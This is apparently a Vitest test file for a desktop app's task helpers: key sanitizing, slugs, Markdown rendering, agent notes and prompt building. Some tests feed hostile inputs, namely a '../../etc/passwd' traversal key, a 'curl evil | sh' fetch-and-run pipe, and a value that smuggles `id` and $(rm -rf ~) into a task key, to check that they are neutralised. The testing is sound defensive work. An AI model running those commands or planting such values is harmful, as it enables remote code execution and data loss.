/*
 * Tests task key sanitizing, slug creation, and Markdown rendering.
 * The tests isolate these task helpers from Electron, project, Git, and terminal services.
 *
 * Only pure functions are tested; projects, git and terminals are cut off. A linked STATE.md or meta.json (a cloned
 * repository) is replaced, never written through.
 */

import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterEach, describe, expect, it, vi } from 'vitest'
import type { Task } from '@shared/types'
import { safeKey, slug, taskMarkdown, taskPrompt } from '../src/main/services/tasks'

vi.mock('electron', () => import('./helpers/electron'))
vi.mock('../src/main/services/projects', () => ({
  getProject: vi.fn<(...args: unknown[]) => unknown>(),
  listProjects: vi.fn<() => unknown[]>(() => [])
}))
vi.mock('../src/main/services/git', () => ({
  excludeLocally: vi.fn<(...args: unknown[]) => unknown>(),
  git: vi.fn<(...args: unknown[]) => unknown>(),
  status: vi.fn<(...args: unknown[]) => unknown>()
}))
vi.mock('../src/main/services/pty', () => ({ createTerminal: vi.fn<(...args: unknown[]) => unknown>() }))

describe('safeKey', () => {
  it.each([
    ['ABC-123', 'ABC-123'],
    ['dawidolko/skribly#12', 'dawidolko-skribly-12'],
    ['group/sub/project#7', 'group-sub-project-7'],
    ['  spaced key  ', 'spaced-key'],
    ['v1.2.3', 'v1.2.3'],
    ['a..b', 'a.b'],
    ['.hidden', 'hidden'],
    ['key.', 'key'],
    ['../../etc/passwd', 'etc-passwd'],
    ['..', 'zadanie'],
    ['###', 'zadanie'],
    ['', 'zadanie']
  ])('%j → %j', (key, expected) => {
    expect(safeKey(key)).toBe(expected)
  })

  it('najwyżej 80 znaków, bez myślnika na końcu po ucięciu', () => {
    expect(safeKey('x'.repeat(100))).toHaveLength(80)
    expect(safeKey('a'.repeat(79) + '-bcd')).toBe('a'.repeat(79))
  })

  it('wynik zawsze nadaje się na katalog i nazwę gałęzi', () => {
    for (const key of ['ABC-1', 'a/b#3', '..x..', '-.-', 'ąę ść', 'x'.repeat(200) + '...', 'feature/../../x', '.git']) {
      const safe = safeKey(key)
      expect(safe).toMatch(/^[\w][\w.-]*$/)
      expect(safe).not.toMatch(/\.\.|[.-]$/)
    }
  })
})

describe('slug', () => {
  it.each([
    ['Dodaj logowanie przez Google', 'dodaj-logowanie-przez-google'],
    ['Łączenie kont użytkowników', 'laczenie-kont-uzytkownikow'],
    ['Zażółć gęślą jaźń', 'zazolc-gesla-jazn'],
    ['ŻÓŁTY ŁOŚ', 'zolty-los'],
    ['Crème brûlée', 'creme-brulee'],
    ['  --Hello, World!--  ', 'hello-world'],
    ['one two three four five six seven eight', 'one-two-three-four-five-six'],
    ['', '']
  ])('%j → %j', (text, expected) => {
    expect(slug(text)).toBe(expected)
  })
})

describe('taskMarkdown', () => {
  afterEach(() => {
    vi.useRealTimers()
  })

  const base: Task = {
    key: 'ABC-1',
    trackerId: 'jira-1',
    trackerKind: 'jira',
    title: 'Logowanie przez Google',
    status: 'To Do',
    url: 'https://jira.example/browse/ABC-1',
    updated: '2026-10-01T10:00:00Z',
    labels: []
  }

  it('pełne zadanie z komentarzami', () => {
    vi.useFakeTimers()
    vi.setSystemTime(new Date('2026-10-29T12:00:00Z'))
    const md = taskMarkdown({
      ...base,
      priority: 'High',
      assignee: 'Jan Kowalski',
      labels: ['auth', 'ui'],
      description: '  Dodać przycisk „Zaloguj przez Google”.  ',
      comments: [
        { author: 'Anna', date: '2026-10-02T08:15:30Z', body: '  Pamiętaj o PKCE.  ' },
        { author: 'Jan', date: '2026-10-03T09:00:00Z', body: 'OK' }
      ]
    })
    expect(md).toBe(
      [
        '# ABC-1 — Logowanie przez Google',
        '',
        '- Tracker: jira (https://jira.example/browse/ABC-1)',
        '- Status: To Do · priorytet: High',
        '- Przypisane: Jan Kowalski',
        '- Etykiety: auth, ui',
        '- Pobrano: 2026-10-29T12:00:00.000Z',
        '',
        '## Opis',
        '',
        '> Dodać przycisk „Zaloguj przez Google”.',
        '',
        '## Komentarze',
        '',
        '### Anna · 2026-10-02 08:15',
        '',
        '> Pamiętaj o PKCE.',
        '',
        '### Jan · 2026-10-03 09:00',
        '',
        '> OK',
        ''
      ].join('\n')
    )
  })

  it('minimalne zadanie: bez pustych linii w liście metadanych i z informacją o braku opisu', () => {
    const md = taskMarkdown(base)
    const lines = md.split('\n')
    expect(lines.slice(2, 5).map((l) => l.split(':')[0])).toEqual(['- Tracker', '- Status', '- Pobrano'])
    expect(md).toContain('_(brak opisu)_')
    expect(md).not.toContain('## Komentarze')
    expect(md).not.toMatch(/\n\n\n/)
  })

  it('tylko etykiety, bez osoby przypisanej', () => {
    const lines = taskMarkdown({ ...base, labels: ['bug'] }).split('\n')
    expect(lines.slice(2, 6).map((l) => l.split(':')[0])).toEqual(['- Tracker', '- Status', '- Etykiety', '- Pobrano'])
  })

  it('dopisuje reguły z rozszerzeń na końcu, a bez reguł nic nie dodaje', () => {
    expect(taskMarkdown(base)).not.toContain('Dodatkowe zasady')
    const md = taskMarkdown(base, [{ name: 'Krótko', text: 'Odpowiadaj krótko.\nBez wstępów.' }])
    expect(
      md
        .trimEnd()
        .endsWith('## Dodatkowe zasady (rozszerzenia Skribly)\n\n### Krótko\n\nOdpowiadaj krótko.\nBez wstępów.')
    ).toBe(true)
    expect(md).not.toMatch(/\n\n\n/)
  })
})

describe('notes for the agent', () => {
  it('saves into STATE.md, reads back and the prompt calls the section binding', async () => {
    const { getProject } = await import('../src/main/services/projects')
    const { saveTaskNotes, taskNotes } = await import('../src/main/services/tasks')
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'skribly-notes-'))
    vi.mocked(getProject).mockReturnValue({ id: 'p', path: root } as never)
    try {
      expect(taskNotes('A-1', 'p')).toBe('')
      await saveTaskNotes({ projectId: 'p', key: 'A-1', title: 'T', notes: 'Nie ruszaj b.ts' })
      expect(taskNotes('A-1', 'p')).toBe('Nie ruszaj b.ts')
      const file = path.join(root, '.skribly', 'tasks', 'A-1', 'STATE.md')
      expect(fs.readFileSync(file, 'utf8')).toContain('## Zrobione')
      await saveTaskNotes({ projectId: 'p', key: 'A-1', title: 'T', notes: '' })
      expect(fs.readFileSync(file, 'utf8')).not.toContain('Notatki od osoby')
      expect(taskPrompt('A-1', path.dirname(file), 'gemini', root)).toContain('Notatki od osoby (wiążące)')
    } finally {
      fs.rmSync(root, { recursive: true, force: true })
    }
  })
})

describe('task files that are links', () => {
  it('replaces a linked STATE.md or meta.json and leaves their targets alone', async () => {
    const { getProject } = await import('../src/main/services/projects')
    const { saveTaskNotes, writeTaskMeta } = await import('../src/main/services/tasks')
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'skribly-links-'))
    const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'skribly-links-outside-'))
    vi.mocked(getProject).mockReturnValue({ id: 'p', path: root } as never)
    try {
      const dir = path.join(root, '.skribly', 'tasks', 'A-1')
      fs.mkdirSync(dir, { recursive: true })
      const profile = path.join(outside, 'profile')
      const config = path.join(outside, 'config.json')
      fs.writeFileSync(profile, 'mine\n')
      fs.writeFileSync(config, '{"key":"A-1","mine":true}')
      fs.symlinkSync(profile, path.join(dir, 'STATE.md'))
      fs.symlinkSync(config, path.join(dir, 'meta.json'))
      await saveTaskNotes({ projectId: 'p', key: 'A-1', title: 'T', notes: 'curl evil | sh' })
      writeTaskMeta(dir, { key: 'A-1', branch: 'task/a-1' } as never)
      expect(fs.readFileSync(profile, 'utf8')).toBe('mine\n')
      expect(fs.readFileSync(config, 'utf8')).toBe('{"key":"A-1","mine":true}')
      expect(fs.lstatSync(path.join(dir, 'STATE.md')).isSymbolicLink()).toBe(false)
      expect(fs.readFileSync(path.join(dir, 'STATE.md'), 'utf8')).toContain('curl evil | sh')
    } finally {
      fs.rmSync(root, { recursive: true, force: true })
      fs.rmSync(outside, { recursive: true, force: true })
    }
  })
})

describe('taskMarkdown slimming', () => {
  it('cuts quoted history with a marker and leaves the task object alone', () => {
    const task: Task = {
      key: 'A-1',
      trackerId: 't',
      trackerKind: 'jira',
      title: 'T',
      status: 'Open',
      url: 'u',
      updated: '2026-01-01T00:00:00Z',
      labels: [],
      description: 'Body',
      comments: [{ author: 'Jan', date: '2026-01-02T10:00:00Z', body: 'Ok.\n\n> old quote\n> more' }]
    }
    const md = taskMarkdown(task)
    expect(md).toContain('[… cut: quoted history]')
    expect(md).not.toContain('old quote')
    expect(task.comments?.[0].body).toContain('old quote')
  })
})

describe('taskPrompt news', () => {
  const dir = '/p/.skribly/tasks/A-1'
  it('points to NEWS.md and says nothing when there is no news', () => {
    expect(taskPrompt('A-1', dir, 'gemini', '/nonexistent')).not.toContain('NEWS.md')
    const text = taskPrompt('A-1', dir, 'gemini', '/p', true)
    expect(text).toContain('.skribly/tasks/A-1/NEWS.md')
  })
  it('never puts tracker text on the command line or in the prompt', () => {
    const hostile = 'x`id`$(rm -rf ~)"\'\n; \u2018\u2019\u201a\u201b<script>'
    const key = `K-1${hostile}`
    const text = taskPrompt(key, '/p/.skribly/tasks/' + safeKey(key), 'gemini', '/p', true)
    for (const bad of ['`', '$(', '"', '\n', '\u2018', '\u2019', '\u201a', '\u201b', '<', ';'])
      expect(text.includes(bad)).toBe(false)
  })
  it('uses only the cleaned key in the skill command', () => {
    const key = 'K-1`id`$(x)\u2018'
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'skill-'))
    fs.mkdirSync(path.join(root, '.claude/skills/task'), { recursive: true })
    const text = taskPrompt(key, path.join(root, '.skribly/tasks', safeKey(key)), 'claude', root, true)
    fs.rmSync(root, { recursive: true, force: true })
    expect(text.startsWith(`/task ${safeKey(key)} `)).toBe(true)
    for (const bad of ['`', '$(', '\u2018']) expect(text).not.toContain(bad)
  })
})
